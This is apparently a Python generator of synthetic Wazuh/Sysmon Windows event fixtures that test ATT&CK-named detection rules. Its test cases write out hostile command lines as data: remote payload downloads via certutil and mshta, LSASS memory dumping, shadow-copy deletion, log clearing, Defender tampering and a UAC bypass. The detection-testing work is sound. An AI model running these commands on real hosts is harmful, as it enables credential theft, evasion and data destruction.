#!/usr/bin/env python3
"""합성(synthetic) 테스트 이벤트 생성기 — 실제 공격으로 만든 로그가 아니다.

모양은 Wazuh 4.9 에이전트가 보내는 Windows 이벤트(archives.json 의 win.*)를 따른다.
  · 값은 Wazuh 매니저가 디코딩한 모양 그대로 (wazuh_format.py): 역슬래시 \\ 와 큰따옴표 \" 가 JSON 이스케이프되고,
    severityValue · level · keywords 가 붙는다 (winevtchannel.c:134, 실제 알림으로 확인 — test_wazuh_format.py)
  · 필드 이름은 Sysmon/Security 스키마의 lowerCamelCase (commandLine, targetObject …)

파일 이름 규칙 (tests/<룰 파일 이름>/):
  tp_syn_NN.jsonl   걸려야 하는 합성 이벤트      tp_real_NN.jsonl  랩에서 실제로 재현한 이벤트
  tn_syn_NN.jsonl   걸리면 안 되는 합성 이벤트   tn_real_NN.jsonl  랩의 실제 정상 이벤트
한 파일 = 이벤트 여러 줄 가능 (상관 룰은 순서 있는 묶음). 실제 로그가 생기면 tp_real_* 를 추가하고 합성은 남겨 둔다.

  python make_synthetic.py        # tests/ 아래 *_syn_* 파일을 다시 쓴다 (real 파일은 건드리지 않음)
"""
import glob
import json
import os
from datetime import datetime, timedelta

from wazuh_format import win_event

HERE = os.path.dirname(os.path.abspath(__file__))
TESTS = os.path.normpath(os.path.join(HERE, "..", "rules", "tests"))
HOST, DC = "WIN10-LAB", "DC01.lab.local"
T0 = datetime(2026, 11, 23, 9, 0, 0)
SYSMON = ("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational")
_seq = [1000]


AUDIT_KW = {4625: "0x8010000000000000"}            # audit failure; other Security events here are audit success


def event(provider, channel, eid, data, t=None, computer=HOST):
    """Build the win.* object exactly as a Wazuh 4.9 manager decodes it (wazuh_format.py: severityValue,
    JSON-escaped values — backslashes AND double quotes —, '-' values dropped)."""
    _seq[0] += 1
    t = t or T0 + timedelta(seconds=_seq[0])
    if channel == "Security":
        level, keywords = "0", AUDIT_KW.get(eid, "0x8020000000000000")
    else:
        level, keywords = "4", "0x8000000000000000"
    return win_event({"providerName": provider, "eventID": str(eid), "version": "0", "level": level, "task": "0",
                      "opcode": "0", "keywords": keywords, "systemTime": t.strftime("%Y-%m-%dT%H:%M:%S.0000000Z"),
                      "eventRecordID": str(_seq[0]), "channel": channel, "computer": computer}, data)


# Sysmon logs the PE OriginalFileName; values read from the binaries' version info on Windows 11 (nltest → nltestrk.exe)
OFN = {"powershell.exe": "PowerShell.EXE", "pwsh.exe": "pwsh.dll", "cmd.exe": "Cmd.Exe", "schtasks.exe": "schtasks.exe",
       "certutil.exe": "CertUtil.exe", "mshta.exe": "MSHTA.EXE", "rundll32.exe": "RUNDLL32.EXE", "vssadmin.exe": "VSSADMIN.EXE",
       "wmic.exe": "wmic.exe", "wbadmin.exe": "WBADMIN.EXE", "net.exe": "net.exe", "net1.exe": "net1.exe",
       "nltest.exe": "nltestrk.exe", "wevtutil.exe": "wevtutil.exe"}


def proc(image, cmd, parent=r"C:\Windows\explorer.exe", user=r"WIN10-LAB\user", ofn=None):
    d = {"image": image, "commandLine": cmd, "parentImage": parent, "user": user, "integrityLevel": "Medium"}
    ofn = ofn or OFN.get(image.rsplit("\\", 1)[-1].lower())
    if ofn:
        d["originalFileName"] = ofn
    return event(*SYSMON, 1, d)


def access(source, target, granted):
    return event(*SYSMON, 10, {"sourceImage": source, "targetImage": target, "grantedAccess": granted})


def regset(target, details, image=r"C:\Windows\System32\reg.exe"):
    return event(*SYSMON, 13, {"eventType": "SetValue", "image": image, "targetObject": target, "details": details})


def pipe(name, image=r"C:\Windows\PSEXESVC.exe"):
    return event(*SYSMON, 17, {"eventType": "CreatePipe", "pipeName": name, "image": image})


def sec(eid, data, t=None, computer=HOST):
    return event("Microsoft-Windows-Security-Auditing", "Security", eid, data, t, computer)


def svc(name, path):
    return event("Service Control Manager", "System", 7045, {"serviceName": name, "imagePath": path,
                                                             "serviceType": "user mode service", "startType": "demand start"})


PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
SYS32 = "C:\\Windows\\System32\\"
HKU = r"HKU\S-1-5-21-1111111111-2222222222-3333333333-1001"
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"


def logon_fail(ip, n, gap, start):
    return [sec(4625, {"targetUserName": "administrator", "logonType": "3", "ipAddress": ip, "status": "0xc000006d"},
                t=start + timedelta(seconds=i * gap)) for i in range(n)]


# 룰 파일 이름 → {"tp": [[이벤트...], ...], "tn": [[...], ...]}   tn 에는 "왜 안 걸려야 하는지" 를 주석으로.
CASES = {
    "T1059.001_powershell_encoded_command": {
        "tp": [[proc(PS, f"powershell.exe -NoP -W Hidden -enc {B64}", parent=SYS32 + "cmd.exe")],
               [proc(PS, f"powershell.exe -EncodedCommand {B64}")],
               [proc(r"C:\Program Files\PowerShell\7\pwsh.exe", f"pwsh -e {B64}")],
               [proc(PS, f"powershell.exe -nop -en {B64}")],                   # 축약형 -en: 실행됨, 옛 정규식은 놓침 (EXP-05)
               [proc(PS, f"powershell.exe \u2013NoProfile \u2013encodedc {B64}")]],  # en-dash + 축약: 실행됨, 옛 정규식 놓침
        "tn": [[proc(PS, r"powershell.exe -ExecutionPolicy Bypass -File C:\scripts\backup.ps1")],      # 인코딩 없음
               [proc(PS, f"powershell.exe -enc {B64}", parent=r"C:\Windows\CCM\CcmExec.exe")],          # SCCM 필터
               [proc(PS, "powershell.exe -Command Get-Process -Name explorer")],                       # -e 가 아닌 옵션
               [proc(PS, 'powershell.exe -Command "Get-Content a.txt | Set-Content b.txt -Encoding UTF8"')]],  # -Encoding ≠ -enc… (SigmaHQ#6694)
    },
    "T1003.001_lsass_memory_access": {
        "tp": [[access(r"C:\Users\user\Downloads\mimikatz.exe", SYS32 + "lsass.exe", "0x1010")],
               [access(r"C:\Tools\procdump64.exe", SYS32 + "lsass.exe", "0x1fffff")]],
        "tn": [[access(r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe", SYS32 + "lsass.exe", "0x1410")],
               [access(r"C:\Tools\taskmgr.exe", SYS32 + "lsass.exe", "0x1000")]],                     # 조회 전용 권한
    },
    "T1003.001_comsvcs_minidump": {
        "tp": [[proc(SYS32 + "rundll32.exe", r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Temp\l.dmp full")]],
        "tn": [[proc(SYS32 + "rundll32.exe", r"rundll32.exe shell32.dll,Control_RunDLL desk.cpl")]],
    },
    "T1547.001_run_key_persistence": {
        "tp": [[regset(HKU + r"\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater", r"C:\Users\user\AppData\Roaming\upd.exe")],
               [regset(r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce\x", "powershell -w hidden -f C:\\Users\\Public\\a.ps1")],
               # regression: Wazuh sees the quote as \" — only selection_rundll can catch this one (no user-writable path)
               [regset(HKU + r"\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Svc", r'"C:\Windows\System32\rundll32.exe" payload.dll,Start')]],
        "tn": [[regset(HKU + r"\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\OneDrive",
                       r'"C:\Users\user\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background')],       # OneDrive 필터
               [regset(r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\SecurityHealth",
                       r"%windir%\system32\SecurityHealthSystray.exe")]],                                  # System32 경로
    },
    "T1053.005_schtasks_suspicious_create": {
        "tp": [[proc(SYS32 + "schtasks.exe", r'schtasks /create /sc minute /mo 5 /tn "Upd" /tr "powershell -w hidden -f C:\Users\Public\u.ps1"')],
               [proc(SYS32 + "schtasks.exe", r'schtasks.exe /create /sc onlogon /tn x /tr C:\Users\user\AppData\Local\Temp\x.exe')],
               # regression: quoted /ru "SYSTEM" reaches Wazuh as /ru \"SYSTEM\" — only selection_action_system can catch it
               [proc(SYS32 + "schtasks.exe", r'schtasks /create /tn "Updater" /tr "C:\Windows\System32\calc.exe" /sc onlogon /ru "SYSTEM"')]],
        "tn": [[proc(SYS32 + "schtasks.exe", r'schtasks /create /sc daily /tn "Backup" /tr "C:\Program Files\Veeam\backup.exe"')],
               [proc(SYS32 + "schtasks.exe", "schtasks /query /fo LIST")]],
    },
    "T1543.003_suspicious_service_install": {
        "tp": [[svc("WinUpdSvc", r"%COMSPEC% /c powershell -nop -w hidden -enc " + B64)],
               [svc("x", r"C:\Users\Public\svc.exe")]],
        "tn": [[svc("VeeamAgent", r'"C:\Program Files\Veeam\Endpoint Backup\Veeam.EndPoint.Service.exe"')]],
    },
    "T1136.001_local_account_created": {
        "tp": [[sec(4720, {"targetUserName": "support_tmp", "subjectUserName": "user"})]],
        "tn": [[sec(4720, {"targetUserName": "newhire01", "subjectUserName": "svc_provision"})]],    # 프로비저닝 계정 필터
    },
    "T1098_added_to_local_admins": {
        "tp": [[sec(4732, {"targetSid": "S-1-5-32-544", "targetUserName": "Administrators", "memberSid": "S-1-5-21-1-2-3-1005"})]],
        "tn": [[sec(4732, {"targetSid": "S-1-5-32-555", "targetUserName": "Remote Desktop Users", "memberSid": "S-1-5-21-1-2-3-1005"})]],
    },
    "T1685.005_event_log_cleared": {
        "tp": [[proc(SYS32 + "wevtutil.exe", "wevtutil cl Security")],
               [proc(SYS32 + "wevtutil.exe", 'wevtutil.exe clear-log "Microsoft-Windows-Sysmon/Operational"')]],
        "tn": [[proc(SYS32 + "wevtutil.exe", "wevtutil qe Security /c:5 /f:text")]],
    },
    "T1110.001_windows_bruteforce": {
        "tp": [logon_fail("192.168.56.20", 15, 2, T0)],                                         # 30초에 15번
        "tn": [logon_fail("192.168.56.21", 5, 2, T0),                                           # 임계값 미만
               logon_fail("192.168.56.22", 12, 30, T0),                                         # 12번이지만 6분에 걸쳐
               [e for i in range(12) for e in logon_fail(f"192.168.56.{100 + i}", 1, 1, T0 + timedelta(seconds=i))]],  # IP 분산 (알려진 사각지대)
    },
    "T1218.005_mshta_remote_script": {
        "tp": [[proc(SYS32 + "mshta.exe", "mshta.exe http://192.168.56.30/a.hta")],
               [proc(SYS32 + "mshta.exe", 'mshta.exe vbscript:Close(Execute("CreateObject(""WScript.Shell"").Run ""calc""")))')]],
        "tn": [[proc(SYS32 + "mshta.exe", r'mshta.exe "C:\Program Files\Vendor\setup.hta"')]],
    },
    "T1105_certutil_download": {
        "tp": [[proc(SYS32 + "certutil.exe", r"certutil.exe -urlcache -split -f http://192.168.56.30/p.exe C:\Users\Public\p.exe")]],
        "tn": [[proc(SYS32 + "certutil.exe", r"certutil -hashfile C:\Tools\setup.exe SHA256")]],
    },
    "T1490_shadow_copy_deletion": {
        "tp": [[proc(SYS32 + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")],
               [proc(SYS32 + r"wbem\WMIC.exe", "wmic shadowcopy delete")]],
        "tn": [[proc(SYS32 + "vssadmin.exe", "vssadmin list shadows")]],
    },
    "T1685_defender_tampering": {
        "tp": [[proc(PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true")],
               [proc(PS, r"powershell Add-MpPreference -ExclusionPath C:\Users\Public")],
               [proc(PS, r"powershell  Add-MpPreference  -ExclusionPath  C:\Users\Public")],          # 공백 두 칸 (EXP-05)
               [proc(PS, "powershell Set-MpPreference \u2013DisableRealtimeMonitoring $true")],        # en-dash 파라미터
               [proc(PS, r"powershell Set-MpPreference -ExclusionProcess C:\Users\Public\x.exe")]],   # Set- 도 제외 추가
        "tn": [[proc(PS, "powershell Get-MpPreference | Select DisableRealtimeMonitoring")],
               [proc(PS, "powershell Get-MpPreference | Select-Object -ExpandProperty ExclusionPath")],
               [proc(PS, "powershell Set-MpPreference -SignatureUpdateInterval 4")]],
    },
    "T1036.003_renamed_system_binary": {
        "tp": [[proc(r"C:\Users\Public\svchost32.exe", rf"C:\Users\Public\svchost32.exe -nop -enc {B64}", ofn="PowerShell.EXE")],
               [proc(r"C:\Users\Public\dllhost.exe",
                     r"C:\Users\Public\dllhost.exe C:\windows\system32\comsvcs.dll, MiniDump 624 C:\Temp\l.dmp full",
                     ofn="RUNDLL32.EXE")],
               [proc(r"C:\Temp\upd.exe", "upd.exe /dclist:lab.local", ofn="nltestrk.exe")]],
        "tn": [[proc(PS, "powershell.exe -Command Get-Date")],                       # 원래 이름 그대로
               [proc(r"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh -Command Get-Date")],   # pwsh.exe 의 OFN 은 pwsh.dll
               [proc(SYS32 + "nltest.exe", "nltest /dsgetdc:lab.local")],             # nltest.exe 의 OFN 은 nltestrk.exe
               [proc(r"C:\Program Files\Git\usr\bin\bash.exe", "bash -l", ofn="bash.exe")]],   # 감시 대상 아님
    },
    "T1087.002_domain_admin_discovery": {
        "tp": [[proc(SYS32 + "net.exe", 'net group "domain admins" /domain')],
               [proc(SYS32 + "nltest.exe", "nltest /dclist:lab.local")]],
        "tn": [[proc(SYS32 + "net.exe", "net user user")]],
    },
    "T1021.002_psexec_named_pipe": {
        "tp": [[pipe(r"\PSEXESVC")], [pipe(r"\PSEXESVC-WIN10-LAB-4242-stdin")]],
        "tn": [[pipe(r"\MSSQL$SQLEXPRESS\sql\query", image=r"C:\Program Files\Microsoft SQL Server\sqlservr.exe")]],
    },
    "T1548.002_fodhelper_uac_bypass": {
        "tp": [[regset(HKU + r"\Software\Classes\ms-settings\shell\open\command\(Default)", r"C:\Users\Public\p.exe",
                       image=PS)]],
        "tn": [[regset(HKU + r"\Software\Classes\.txt\OpenWithProgids\txtfile", "(Empty)")]],
    },
    "T1558.003_kerberoasting_rc4": {
        "tp": [[sec(4769, {"serviceName": "svc_sql", "ticketEncryptionType": "0x17", "status": "0x0",
                           "ipAddress": "::ffff:192.168.56.20", "targetUserName": "user@LAB.LOCAL"}, computer=DC)]],
        "tn": [[sec(4769, {"serviceName": "svc_sql", "ticketEncryptionType": "0x12", "status": "0x0"}, computer=DC)],   # AES
               [sec(4769, {"serviceName": "WIN10-LAB$", "ticketEncryptionType": "0x17", "status": "0x0"}, computer=DC)]],  # 컴퓨터 계정
    },
}


def main():
    n = 0
    for stem, kinds in CASES.items():
        d = os.path.join(TESTS, stem)
        os.makedirs(d, exist_ok=True)
        for old in glob.glob(os.path.join(d, "*_syn_*.jsonl")):
            os.remove(old)
        for kind, cases in kinds.items():
            for i, evs in enumerate(cases, 1):
                with open(os.path.join(d, f"{kind}_syn_{i:02d}.jsonl"), "w", encoding="utf-8", newline="\n") as f:
                    f.writelines(json.dumps(e, ensure_ascii=False) + "\n" for e in evs)
                n += 1
    print(f"합성 테스트 파일 {n}개 → {TESTS}")


if __name__ == "__main__":
    main()
